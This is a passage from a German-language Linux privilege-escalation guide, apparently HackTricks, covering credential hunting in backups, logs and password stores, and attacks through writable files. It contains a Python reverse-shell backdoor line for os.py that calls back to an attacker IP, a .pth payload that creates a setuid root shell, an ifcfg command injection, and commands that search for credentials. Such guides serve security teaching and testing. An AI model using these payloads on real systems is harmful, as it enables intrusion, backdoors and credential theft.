Bevorzugen Sie **lesbare Archive, die einem anderen Benutzer gehören** , in Sicherungsverzeichnissen, insbesondere Archive im Besitz von root sowie solche, auf die über eine Gruppenmitgliedschaft zugegriffen werden kann. Ein altes Archiv kann eine Konfiguration oder ein Authentifizierungsgeheimnis enthalten, auch wenn die aktive Kopie geschützt ist. Bei einer lokalen Sicherungsoberfläche wie [Backrest](https://garethgeorge.github.io/backrest/) sollten Sie das effektive Konto des Dienstes prüfen und feststellen, ob ein Benutzer mit geringeren Berechtigungen dessen Konfiguration lesen oder sich an der Oberfläche authentifizieren kann. Die [Hooks](https://garethgeorge.github.io/backrest/docs/hooks) und die [Restic-Befehlsschnittstelle](https://github.com/garethgeorge/backrest/blob/main/proto/v1/service.proto) können mit den Datei- und Befehlsberechtigungen des Daemons arbeiten; Ein Listener, der ausschließlich auf Loopback lauscht, bestimmt allein noch nicht die Auswirkungen. Backrests `passwordBcrypt` ist in seinem [Authentifizierungscode](https://github.com/garethgeorge/backrest/blob/main/internal/auth/auth.go) ein Base64-codierter bcrypt-Hash, kein Klartextpasswort. Bestätigen Sie die Dienstidentität, gültige Anmeldedaten und den Zugriff auf den relevanten Plan oder das Repository, bevor Sie ein offengelegtes Archiv oder eine Benutzeroberfläche als Berechtigungsgrenze behandeln.

```bash
find /var /etc /bin /sbin /home /usr/local/bin /usr/local/sbin /usr/bin /usr/games /usr/sbin /root /tmp -type f \( -name "*backup*" -o -name "*\.bak" -o -name "*\.bck" -o -name "*\.bk" \) 2>/dev/null
```

### <span class="translation-source-anchor" id="known-files-containing-passwords"></span>Bekannte Dateien mit Passwörtern

Sehen Sie sich den Code von [**linPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/linPEAS) an. Er sucht nach **mehreren möglichen Dateien, die Passwörter enthalten könnten**.\
**Ein weiteres interessantes Tool** , das Sie dafür verwenden können, ist [**LaZagne**](https://github.com/AlessandroZ/LaZagne). Dabei handelt es sich um eine Open-Source-Anwendung, mit der sich zahlreiche Passwörter abrufen lassen, die auf einem lokalen Windows-, Linux- oder Mac-Computer gespeichert sind.

Wenn `/etc/guacamole/guacamole.properties` lesbar ist, überprüfen Sie die Datenbankverbindungseinstellungen `mysql-*`, `postgresql-*` oder `sqlserver-*`. Wenn das Konto zum Lesen der Guacamole-JDBC-Tabellen berechtigt ist, kann `guacamole_connection_parameter` gespeicherte Werte für SSH-`username`, `password`, `private-key` oder `passphrase` enthalten. Beginnen Sie mit Verbindungs-IDs und Parameternamen und prüfen Sie anschließend nur die relevanten Zeilen. Ein gespeicherter Wert kann ein dynamisches Token oder ein Tresorverweis sein und muss kein wiederverwendbares Geheimnis darstellen. Siehe das [Guacamole-JDBC-Schema](https://guacamole.apache.org/doc/gug/jdbc-auth-schema.html) und die [SSH-Verbindungsparameter](https://guacamole.apache.org/doc/gug/configuring-guacamole.html).

Der [Passwortmanager pswm](https://github.com/Julynx/pswm#usage) speichert standardmäßig einen verschlüsselten Tresor unter `~/.local/share/pswm/pswm`. Wenn der Tresor eines anderen Benutzers sichtbar ist, prüfen Sie dessen Eigentümer und ob Ihr Konto tatsächlich darauf zugreifen kann. Der Tresorpfad allein gibt keine Anmeldedaten preis. Das Wiederherstellen des Masterpassworts, das Finden eines wiederverwendbaren Kontopassworts und das Bestätigen der Berechtigungen dieses Kontos sind getrennte Schritte.

Die [Standarddatenbank von Passpie](https://passpie.readthedocs.io/en/latest/faq.html#what-is-a-passpie-database) befindet sich unter `~/.passpie/`. Sie enthält einen Schlüsselbund `.keys` und verschlüsselte Anmeldedatendateien `.pass` in Gruppenverzeichnissen. Ein sichtbares Datenbankverzeichnis ist lediglich ein Hinweis auf einen Pfad: Bestätigen Sie den Zugriff auf den Schlüssel und den relevanten verschlüsselten Eintrag, eine gegebenenfalls erforderliche Masterpassphrase sowie, ob die wiederhergestellten Anmeldedaten zu einem Konto mit höheren Berechtigungen gehören. Passpie unterstützt außerdem [benutzerdefinierte Datenbankpfade](https://passpie.readthedocs.io/en/latest/getting_started.html#multiple-databases); der Standardpfad deckt daher nicht alle Möglichkeiten ab. Eine automatisierte Aufzählung sollte Metadaten auflisten, ohne Anmeldedaten zu exportieren oder Schlüsselmaterial auszugeben.

### <span class="translation-source-anchor" id="logs"></span>Protokolle

Wenn Sie Protokolle lesen können, finden Sie darin möglicherweise **interessante/vertrauliche Informationen**. Je ungewöhnlicher das Protokoll ist, desto interessanter dürfte es sein.\
Außerdem können manche „**schlecht**“ konfigurierten (manipulierten?) **Audit-Protokolle** es ermöglichen, **Passwörter** darin aufzuzeichnen, wie in diesem Beitrag erläutert: [https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux/](https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux/).<sup>[[36]](#references)</sup>

```bash
aureport --tty | grep -E "su |sudo " | sed -E "s,su|sudo,${C}[1;31m&${C}[0m,g"
grep -RE 'comm="su"|comm="sudo"' /var/log* 2>/dev/null
```

Zum **Lesen von Protokollen ist die Gruppe** [**adm**](../../user-information/interesting-groups-linux-pe/index.html#adm-group) sehr hilfreich.

### <span class="translation-source-anchor" id="shell-files"></span>Shell-Dateien

```bash
~/.bash_profile # if it exists, read it once when you log in to the shell
~/.bash_login # if it exists, read it once if .bash_profile doesn't exist
~/.profile # if it exists, read once if the two above don't exist
/etc/profile # only read if none of the above exists
~/.bashrc # if it exists, read it every time you start a new shell
~/.bash_logout # if it exists, read when the login shell exits
~/.zlogin #zsh shell
~/.zshrc #zsh shell
```

### <span class="translation-source-anchor" id="generic-creds-searchregex"></span>Allgemeine Suche nach Anmeldedaten/Regex

Sie sollten auch nach Dateien suchen, die das Wort „**Passwort**“ im **Namen** oder im **Inhalt** enthalten, und in Protokollen nach IP-Adressen und E-Mail-Adressen sowie nach Hashes anhand von regulären Ausdrücken suchen.\
Ich werde hier nicht auflisten, wie man all das macht. Wenn du interessiert bist, kannst du dir die letzten Prüfungen ansehen, die [**linpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/blob/master/linPEAS/linpeas.sh) durchführt.

## <span class="translation-source-anchor" id="writable-files"></span>Beschreibbare Dateien

### <span class="translation-source-anchor" id="python-library-hijacking"></span>Hijacking von Python-Bibliotheken

Wenn du weißt, **wo** ein Python-Skript ausgeführt wird, und du **in diesen Ordner schreiben** oder **Python-Bibliotheken ändern** kannst, kannst du die OS-Bibliothek ändern und mit einer Hintertür versehen (wenn du in den Ordner schreiben kannst, in dem das Python-Skript ausgeführt wird, kopiere die Bibliothek os.py dorthin).

Um die **Bibliothek mit einer Hintertür zu versehen** , füge einfach die folgende Zeile am Ende der Bibliothek os.py hinzu (IP und PORT ändern):

```python
import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.10.14.14",5678));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);
```

#### <span class="translation-source-anchor" id="writable-pth-processed-by-siteaddsitedir"></span>Beschreibbare `.pth`-Datei, die von `site.addsitedir()` verarbeitet wird

Behandle `site.addsitedir(DIR)` nicht als gleichbedeutend mit `sys.path.append(DIR)`. Die Funktion verarbeitet außerdem jede `*.pth`-Datei in `DIR`. Eine Zeile, die mit `import` gefolgt von einem Leerzeichen oder Tabulator beginnt, wird als Python-Code ausgeführt. Pfadzeilen werden stattdessen relativ zum Site-Verzeichnis aufgelöst und nur hinzugefügt, wenn sie existieren.<sup>[[38]](#references)</sup>

Dies führt zu einer Rechteausweitung, wenn ein mit sudo ausführbares oder anderweitig privilegiertes Python-Programm `site.addsitedir()` für ein Verzeichnis aufruft, das für den aktuellen Benutzer oder eine seiner Gruppen beschreibbar ist. Der Code in der `.pth`-Datei wird ausgeführt, während das privilegierte Programm seinen Importpfad einrichtet, noch bevor seine reguläre Aktion gestartet wird.<sup>[[38]](#references)[[39]](#references)</sup>

```bash
# Find explicit consumers and inspect every selected directory's ownership
grep -R "site\.addsitedir" /opt /usr/local 2>/dev/null
namei -l /opt/app/plugins/dev
find /opt/app/plugins/dev -maxdepth 1 -type f -name '*.pth' -ls

# Verify execution through a one-line path configuration file
printf '%s\n' "import os; os.system('id')" > /opt/app/plugins/dev/probe.pth
sudo /usr/bin/python3 /opt/app/controller.py status
```

Ausführbarer Inhalt einer `.pth`-Datei muss in eine einzige Zeile passen, aber mit Semikolons lassen sich mehrere Anweisungen angeben. Beispielsweise kann ein Ausführungspfad mit Root-Rechten eine setuid-Kopie von Bash erstellen; rufe Bash mit `-p` auf, damit die effektive ID erhalten bleibt.<sup>[[39]](#references)</sup>

```bash
printf '%s\n' "import os; os.system('cp /bin/bash /tmp/rootshell; chmod 4755 /tmp/rootshell')" \
  > /opt/app/plugins/dev/pwn.pth
sudo /usr/bin/python3 /opt/app/controller.py status
/tmp/rootshell -p
```

Die Option `-S` deaktiviert lediglich die automatische `site`-Initialisierung von Python. Sie schützt kein Programm, das `site` explizit importiert und `site.addsitedir()` aufruft. Entferne für Angreifer beschreibbare Verzeichnisse aus privilegierten Importpfaden und stelle sicher, dass das Verzeichnis und seine `.pth`-Dateien dem privilegierten Administrator gehören und nur von ihm beschreibbar sind.<sup>[[38]](#references)[[39]](#references)</sup>

### <span class="translation-source-anchor" id="logrotate-exploitation"></span>Ausnutzung von Logrotate

Ein privilegierter `logrotate`-Job kann einen dateiübergreifenden Schreibpfad schaffen, wenn er tatsächlich ein Protokoll in einem Verzeichnis rotiert, das ein Benutzer mit geringeren Rechten während der Rotation ersetzen oder umleiten kann. Ein beschreibbares Protokoll allein ist lediglich ein Hinweis. Prüfe die genaue aktive Regel und ihre Direktiven `create`, `olddir` und `su`; die effektive Identität des Schedulers; die Schreib- und Suchrechte für das übergeordnete Verzeichnis des Protokolls; sowie, ob die installierte Version und Richtlinie eine Änderung des Ziels zulassen. Eine spätere privilegierte Shell muss die resultierende Datei außerdem laden, damit das Schreiben in eine Startdatei zur Befehlsausführung führt. Untersuche Zeitplan, Regel, Version/Paketierung und Metadaten des Pfads, ohne eine Rotation auszulösen oder den Race-Zustand auszunutzen.

> [!TIP]
> Betrachte `3.18.0` oder irgendeine Versionsangabe nicht allein als Grenze für die Ausnutzbarkeit. [Das Änderungsprotokoll des Upstream-Projekts](https://github.com/logrotate/logrotate/blob/main/ChangeLog.md) dokumentiert die Härtung von Verzeichnissen und symbolischen Links in mehreren Releases, und Distributionen können Korrekturen zurückportieren. Das [Upstream-Handbuch](https://github.com/logrotate/logrotate/blob/main/logrotate.8.in) empfiehlt `su`, wenn Root Protokolle in Verzeichnissen rotiert, die von nicht privilegierten Benutzern kontrolliert werden; überprüfe die effektive Regel und das tatsächliche Verhalten.

Ausführlichere Informationen zur Schwachstelle findest du auf dieser Seite: [https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition](https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition).<sup>[[37]](#references)</sup>

Du kannst diese Schwachstelle mit [**logrotten**](https://github.com/whotwagner/logrotten) ausnutzen.

Diese Schwachstelle ähnelt stark [**CVE-2016-1247**](https://www.cvedetails.com/cve/CVE-2016-1247/) **(Nginx-Protokolle),** daher solltest du jedes Mal, wenn du Protokolle verändern kannst, prüfen, wer diese verwaltet und ob du deine Berechtigungen erhöhen kannst, indem du die Protokolldateien durch symbolische Links ersetzt.

### <span class="translation-source-anchor" id="etcsysconfignetwork-scripts-centosredhat"></span>/etc/sysconfig/network-scripts/ (CentOS/Red Hat)

**Referenz zur Schwachstelle:** [**https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure\&qid=e026a0c5f83df4fd532442e1324ffa4f**](https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure&qid=e026a0c5f83df4fd532442e1324ffa4f).<sup>[[20]](#references)</sup>

Eine `ifcfg-*`-Datei ist ein Ansatzpunkt für die Prüfung, wenn ein Benutzer mit geringeren Berechtigungen sie erstellen oder ändern kann **und** ein privilegierter Netzwerkaktivierungspfad genau diese Datei einliest. Prüfe die effektiven Datei- und Verzeichnisberechtigungen, die ausgewählte Schnittstelle, die installierte Implementierung von `ifup`/`ifdown` und, wer sie aufruft. Eine beschreibbare Datei allein führt nicht zur Ausführung. [Der Netzwerkleitfaden für RHEL 7 von Red Hat](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/7/html/networking_guide/sec-using_networkmanager_with_sysconfig_files) unterscheidet zwischen älteren Netzwerkskripten und NetworkManager: Letzterer löst Ersteren nicht selbst aus. [Die RHEL-8-Dokumentation](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/8/html/configuring_and_managing_networking/assembly_legacy-network-scripts-support-in-rhel_configuring-and-managing-networking) hält fest, dass die standardmäßigen `ifup`/`ifdown`-Befehle NetworkManager verwenden, während das optionale Legacy-Paket Shell-Skripte bereitstellt.

Auf einem System, das tatsächlich privilegierte Legacy-Skripte verwendet, kann eine nicht in Anführungszeichen gesetzte, von der Shell eingelesene `ifcfg-*`-Zuweisung wie `NAME=` eine Grenze zur Codeausführung überschreiten. Überprüfe den genauen Parser, den Wert und den Aktivierungspfad; leite nicht allein aus dem Dateinamen oder der Präsenz von NetworkManager ab, dass die Shell den Inhalt interpretiert. Ein Wrapper, der über sudo ausgeführt werden darf, Benutzereingaben in eine `ifcfg-*`-Datei schreibt und anschließend das Legacy-`ifup` aufruft, bietet einen separaten Weg über diese Grenze – auch wenn der Benutzer die Datei nicht direkt bearbeiten kann.

Zum Beispiel: _/etc/sysconfig/network-scripts/ifcfg-1337_

```bash
NAME=Network /bin/id
ONBOOT=yes
DEVICE=eth0
```

(_Beachte das Leerzeichen zwischen Network und /bin/id_)

### <span class="translation-source-anchor" id="init-initd-systemd-and-rcd"></span>**init, init.d, systemd und rc.d**

Das Verzeichnis `/etc/init.d` enthält **Skripte** für System V init (SysVinit), das **klassische Linux-Dienstverwaltungssystem**. Es umfasst Skripte zum `start`, `stop`, `restart` und manchmal zum `reload` von Diensten. Diese können direkt oder über symbolische Links in `/etc/rc?.d/` ausgeführt werden. Auf Red-Hat-Systemen gibt es als alternativen Pfad `/etc/rc.d/init.d`.

Andererseits ist `/etc/init` mit **Upstart** verbunden, einem neueren, von Ubuntu eingeführten **Dienstverwaltungssystem** , das Konfigurationsdateien für Verwaltungsaufgaben von Diensten verwendet. Trotz des Wechsels zu Upstart werden SysVinit-Skripte dank einer Kompatibilitätsschicht in Upstart weiterhin parallel zu Upstart-Konfigurationen verwendet.

**systemd** ist ein moderner Initialisierungs- und Dienstmanager mit erweiterten Funktionen wie dem bedarfsgesteuerten Start von Daemons, der Verwaltung von Automounts und Momentaufnahmen des Systemzustands. Es organisiert Dateien unter `/usr/lib/systemd/` für Distributionspakete und unter `/etc/systemd/system/` für Änderungen durch Administratoren und vereinfacht so die Systemverwaltung.<sup>[[21]](#references)</sup>

## <span class="translation-source-anchor" id="other-tricks"></span>Weitere Tricks

### <span class="translation-source-anchor" id="nfs-privilege-escalation"></span>Berechtigungserweiterung über NFS


{{#ref}}
../../interesting-files-permissions/nfs-no_root_squash-misconfiguration-pe.md
{{#endref}}

### <span class="translation-source-anchor" id="escaping-from-restricted-shells"></span>Aus eingeschränkten Shells ausbrechen


{{#ref}}
../../main-system-information/escaping-from-limited-bash.md
{{#endref}}

### <span class="translation-source-anchor" id="cisco---vmanage"></span>Cisco – vManage


{{#ref}}
../../../network-services-pentesting/cisco-sd-wan-manager-local-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="android-rooting-frameworks-manager-channel-abuse"></span>Android-Rooting-Frameworks: Missbrauch des Manager-Kanals

Android-Rooting-Frameworks hooken häufig einen Systemaufruf, um einem Userspace-Manager privilegierte Kernel-Funktionen bereitzustellen. Eine schwache Authentifizierung des Managers (z. B. Signaturprüfungen anhand der FD-Reihenfolge oder unsichere Passwortverfahren) kann es einer lokalen App ermöglichen, sich als Manager auszugeben und auf bereits gerooteten Geräten Root-Rechte zu erlangen. Weitere Informationen und Details zur Ausnutzung finden Sie hier:


{{#ref}}
../../../mobile-pentesting/android-app-pentesting/android-rooting-frameworks-manager-auth-bypass-syscall-hook.md
{{#endref}}

## <span class="translation-source-anchor" id="vmware-tools-service-discovery-lpe-cwe-426-via-regex-based-exec-cve-2025-41244"></span>LPE durch Diensterkennung in VMware Tools (CWE-426) mittels regexbasierter Ausführung (CVE-2025-41244)

Die regexgesteuerte Diensterkennung in VMware Tools/Aria Operations kann einen Binärpfad aus den Befehlszeilen von Prozessen extrahieren und ihn mit -v in einem privilegierten Kontext ausführen. Zu großzügige Muster (z. B. mit \S) können auf von Angreifern bereitgestellte Listener an beschreibbaren Speicherorten (z. B. /tmp/httpd) passen und so zur Ausführung als Root führen (CWE-426: Nicht vertrauenswürdiger Suchpfad).<sup>[[27]](#references)</sup>

Weitere Informationen und ein verallgemeinertes Muster, das auf andere Erkennungs- und Überwachungs-Stacks anwendbar ist, finden Sie hier:

{{#ref}}
../../main-system-information/kernel-lpe-cves/vmware-tools-service-discovery-untrusted-search-path-cve-2025-41244.md
{{#endref}}

## <span class="translation-source-anchor" id="kernel-security-protections"></span>Kernel-Sicherheitsschutzmaßnahmen

- [https://github.com/a13xp0p0v/kconfig-hardened-check](https://github.com/a13xp0p0v/kconfig-hardened-check)
- [https://github.com/a13xp0p0v/linux-kernel-defence-map](https://github.com/a13xp0p0v/linux-kernel-defence-map)

## <span class="translation-source-anchor" id="more-help"></span>Weitere Hilfe

[Statische Impacket-Binärdateien](https://github.com/ropnop/impacket_static_binaries)

## <span class="translation-source-anchor" id="linuxunix-privesc-tools"></span>Tools zur Rechteausweitung unter Linux/Unix

### <span class="translation-source-anchor" id="best-tool-to-look-for-linux-local-privilege-escalation-vectors-linpeas"></span>**Bestes Tool zum Auffinden lokaler Privilege-Escalation-Angriffsvektoren unter Linux:** [**LinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/linPEAS)

**LinEnum**: [https://github.com/rebootuser/LinEnum](https://github.com/rebootuser/LinEnum)(Option -t)\
**Aufzählungen**: [https://github.com/luke-goddard/enumy](https://github.com/luke-goddard/enumy)\
**Unix-Prüfung auf Rechteausweitung:** [http://pentestmonkey.net/tools/audit/unix-privesc-check](http://pentestmonkey.net/tools/audit/unix-privesc-check)\
**Linux-Berechtigungsprüfer:** [www.securitysift.com/download/linuxprivchecker.py](http://www.securitysift.com/download/linuxprivchecker.py)\
**BeeRoot:** [https://github.com/AlessandroZ/BeRoot/tree/master/Linux](https://github.com/AlessandroZ/BeRoot/tree/master/Linux)\
**Kernelpop:** Kernel-Schwachstellen unter Linux und macOS aufzählen [https://github.com/spencerdodd/kernelpop](https://github.com/spencerdodd/kernelpop)\
**Metasploit:** _**multi/recon/local_exploit_suggester**_\
**Linux-Exploit-Sucher:** [https://github.com/mzet-/linux-exploit-suggester](https://github.com/mzet-/linux-exploit-suggester)\
**EvilAbigail (physischer Zugriff):** [https://github.com/GDSSecurity/EvilAbigail](https://github.com/GDSSecurity/EvilAbigail)\
**Zusammenstellung weiterer Skripte**: [https://github.com/1N3/PrivEsc](https://github.com/1N3/PrivEsc)



## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [0xdf – HTB Planning (Rechteausweitung über die Crontab-Oberfläche, Wiederverwendung von ZIP-Passwörtern)](https://0xdf.gitlab.io/2025/09/13/htb-planning.html)
- [2] [0xdf – HTB Era: gefälschtes .text_sig-Payload für einen per Cron ausgeführten Monitor](https://0xdf.gitlab.io/2025/11/29/htb-era.html)
- [3] [0xdf – Holiday Hack Challenge 2025: Umgehung von Neighborhood Watch (sudo env_keep PATH-Hijacking)](https://0xdf.gitlab.io/holidayhack2025/act1/neighborhood-watch)
- [4] [alseambusher/crontab-ui](https://github.com/alseambusher/crontab-ui)
- [5] [Grundlegende Linux-Berechtigungseskalation](https://blog.g0tmi1k.com/2011/08/basic-linux-privilege-escalation/)
- [6] [Leitfaden zur Linux-Berechtigungseskalation](https://payatu.com/guide-linux-privilege-escalation/)
- [7] [Angriff und Verteidigung: Linux-Techniken zur Berechtigungseskalation von 2016](https://pen-testing.sans.org/resources/papers/gcih/attack-defend-linux-privilege-escalation-techniques-2016-152744)
- [8] [Niemand erwartet die Befehlsausführung!](http://0x90909090.blogspot.com/2015/07/no-one-expect-command-execution.html)
- [9] [Sudo (LD_PRELOAD) (Linux-Berechtigungseskalation)](https://touhidshaikh.com/blog/?p=827)
- [10] [lpeworkshop – Durchgang durch die Laborübungen - Linux.pdf](https://github.com/sagishahar/lpeworkshop/blob/master/Lab%20Exercises%20Walkthrough%20-%20Linux.pdf)
- [11] [frizb/Linux-Privilege-Escalation: Tipps und Tricks zur Linux-Berechtigungseskalation](https://github.com/frizb/Linux-Privilege-Escalation)
- [12] [lucyoa/kernel-exploits](https://github.com/lucyoa/kernel-exploits)
- [13] [rtcrowley/linux-private-i: Linux-Enumeration- und Berechtigungseskalationstool](https://github.com/rtcrowley/linux-private-i)
- [14] [Was ist ein Socket?](https://www.linux.com/news/what-socket/)
- [15] [Peppo (Proving Grounds): Lösungsbericht](https://muzec0318.github.io/posts/PG/peppo.html)
- [16] [Auf zum D-BUS](https://www.linuxjournal.com/article/7744)
- [17] [SUID-ausführbare Dateien: Linux-Berechtigungseskalation](https://blog.certcube.com/suid-executables-linux-privilege-escalation/)
- [18] [Sudo Teil 2 – Linux-Berechtigungseskalation](https://juggernaut-sec.com/sudo-part-2-lpe)
- [19] [ACLs unter Linux verwalten](https://linuxconfig.org/how-to-manage-acls-on-linux)
- [20] [Redhat/CentOS-Rootzugriff über network-scripts](https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure&qid=e026a0c5f83df4fd532442e1324ffa4f)
- [21] [Was ist systemd?](https://www.linode.com/docs/guides/what-is-systemd/)
- [22] [0xdf – HTB Eureka (Bash-Arithmetikinjektion über Logs, Angriffskette insgesamt)](https://0xdf.gitlab.io/2025/08/30/htb-eureka.html)
- [23] [GNU-Bash-Handbuch – BASH_ENV (nicht interaktive Startdatei)](https://www.gnu.org/software/bash/manual/bash.html#index-BASH_005fENV)
- [24] [0xdf – HTB Environment (sudo env_keep BASH_ENV → Root)](https://0xdf.gitlab.io/2025/09/06/htb-environment.html)
- [25] [0xdf – HTB Previous (sudo terraform dev_overrides + TF_VAR-Symlink zur Berechtigungseskalation)](https://0xdf.gitlab.io/2026/01/10/htb-previous.html)
- [26] [0xdf – HTB Slonik (pg_basebackup-Cronjob-Kopie → SUID-Bash)](https://0xdf.gitlab.io/2026/02/12/htb-slonik.html)
- [27] [NVISO – Sie nennen es, VMware hebt es an (CVE-2025-41244)](https://blog.nviso.eu/2025/09/29/you-name-it-vmware-elevates-it-cve-2025-41244/)
- [28] [Stratascale – CVE-2025-32463: Sudo-Chroot-Berechtigungserweiterung](https://www.stratascale.com/resource/cve-2025-32463-sudo-chroot-elevation-of-privilege/)
- [29] [Rich Mirch – Sudo-Schwachstellen zur Berechtigungserweiterung CVE-2025-32462 und CVE-2025-32463](https://blog.mirch.io/sudo-elevation-of-privilege-vulnerabilities/)
- [30] [0xdf – HTB: Durchsucht](https://0xdf.gitlab.io/2026/03/28/htb-browsed.html)
- [31] [PEP 3147 – PYC-Repository-Verzeichnisse](https://peps.python.org/pep-3147/)
- [32] [Python-importlib-Dokumentation](https://docs.python.org/3/library/importlib.html)
- [33] [polkit/polkit-Problem Nr. 74](https://gitlab.freedesktop.org/polkit/polkit/issues/74)
- [34] [mirchr/security-research](https://github.com/mirchr/security-research/blob/master/vulnerabilities/CVE-2018-19788.sh)
- [35] [Tweet von @paragonsec](https://twitter.com/paragonsec/status/1071152249529884674)
- [36] [redsiege.com – Passwörter unter Linux protokollieren](https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux)
- [37] [tech.feedyourhead.at – Details zu einer Race Condition in Logrotate](https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition)
- [38] [Python-3.10-Dokumentation – `site` und Pfadkonfigurationsdateien](https://docs.python.org/3.10/library/site.html)
- [39] [0xdf – HTB: SmartHire](https://0xdf.gitlab.io/2026/09/26/htb-smarthire.html)
{{#include ../../../banners/hacktricks-training.md}}
